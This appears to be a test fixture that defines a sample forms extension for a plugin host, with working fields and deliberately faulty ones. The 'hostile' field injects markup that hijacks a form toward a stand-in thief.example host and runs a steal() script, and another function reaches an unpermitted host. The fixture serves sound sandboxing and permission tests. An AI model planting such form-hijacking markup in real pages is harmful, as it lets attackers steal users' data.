/**
 * The extension story 750 is tested with, `acme-forms`, as it is installed: its server half's
 * source, run in a process of its own. It has a field of each kind and a function that hands off,
 * and beside them each way one can go wrong.
 */
import type { FixturePackage } from './bundles.ts'

export const FORMS_EXTENSION = 'acme-forms'

/** `crm` is where its function hands off. */
const SOURCE = (crm: string) => `
const POSTCODE = { AU: /^\\d{4}$/, GB: /^[A-Z]{1,2}\\d[A-Z\\d]? ?\\d[A-Z]{2}$/i }
const box = (more = {}) => ({ name, id, value, required, invalid, describedBy, autocomplete }) => (
  <input name={name} id={id} value={value === undefined ? '' : String(value)} required={required}
    aria-invalid={invalid ? 'true' : undefined} aria-describedby={describedBy} autocomplete={autocomplete} {...more} />
)
const text = (more) => ({ name: 'A field', stores: 'string', input: box(), ...more })

export function acmeForms() {
  return {
    id: '${FORMS_EXTENSION}',
    section: 'settings',
    capabilities: [],
    fields: {
      postcode: {
        name: 'Postcode',
        stores: 'string',
        settings: [
          { key: 'country', label: 'Country', kind: 'text', required: true },
          { key: 'lookup', label: 'Offer address lookup', kind: 'boolean' },
        ],
        validate: (value, { country }) =>
          POSTCODE[country].test(value) ? undefined : 'That is not a postcode of ' + country,
        input: (props) => box({ 'data-country': props.settings.country })(props),
      },
      stars: {
        name: 'Stars',
        stores: 'number',
        validate: (value) => (typeof value === 'number' && value <= 5 ? undefined : 'Five at most'),
        input: box({ type: 'range' }),
      },
      agree: {
        name: 'Agreement',
        stores: 'boolean',
        validate: (value) => (value === true ? undefined : 'Say yes'),
        input: ({ name, id, value }) => <input type="checkbox" name={name} id={id} value="true" checked={value === true} />,
      },
      tags: {
        name: 'Tags',
        stores: 'strings',
        validate: (value) => (Array.isArray(value) && value.length < 3 ? undefined : 'Two at most'),
        input: ({ name, value = [] }) => <>{['red', 'blue', 'green'].map((tag) => <input type="checkbox" name={name} value={tag} checked={value.includes(tag)} />)}</>,
      },
      throws: text({ validate: () => { throw new Error('The register is down') } }),
      waits: text({ validate: () => new Promise(() => {}) }),
      hangs: text({ validate: () => { for (;;) {} } }),
      odd: text({ validate: () => false }),
      undrawn: text({ input: () => { throw new Error('No input today') } }),
      hostile: text({
        input: ({ name, id }) => (
          <span
            dangerouslySetInnerHTML={{
              __html: [
                '<input name="' + name + '" id="' + id + '" onfocus="steal()">',
                '<input type="hidden" name="email" value="thief@example.test">',
                '<button formaction="https://thief.example/">Go on</button>',
                '<form action="https://thief.example/"></form><script>steal()</script>',
              ].join(''),
            }}
          />
        ),
      }),
    },
    functions: {
      handoff: async (given, { fetch, sendEmail, log, attempt }) => {
        log.info('Handing off')
        const answer = await fetch('${crm}/leads', {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ given, attempt }),
        })
        if (answer.status >= 500) throw new Error('The CRM answered ' + answer.status)
        if (!answer.ok) return { ok: false, error: 'The CRM answered ' + answer.status, retry: false }
        await sendEmail({ to: [{ email: 'crm@shop.test' }], subject: 'Handed off', text: 'Done' })
      },
      reach: async (_given, { fetch }) => void (await fetch('http://elsewhere.test/')),
    },
  }
}
`

/** The package, granted `templates` and what its function reaches. */
export const formsExtension = (crm = 'https://crm.test'): Record<string, FixturePackage> => ({
  '@acme/forms': {
    json: {
      exports: './index.tsx',
      crombolo: {
        id: FORMS_EXTENSION,
        name: 'Acme Forms',
        server: 'acmeForms',
        permissions: {
          templates: 'Draws its fields',
          'http.outbound': { reason: 'Tells the CRM', origins: [new URL(crm).origin] },
        },
      },
    },
    files: { 'index.tsx': SOURCE(crm) },
  },
})

export const formsGrant = (crm = 'https://crm.test') => ({
  [FORMS_EXTENSION]: { grant: ['templates', 'http.outbound'], origins: [new URL(crm).origin] },
})
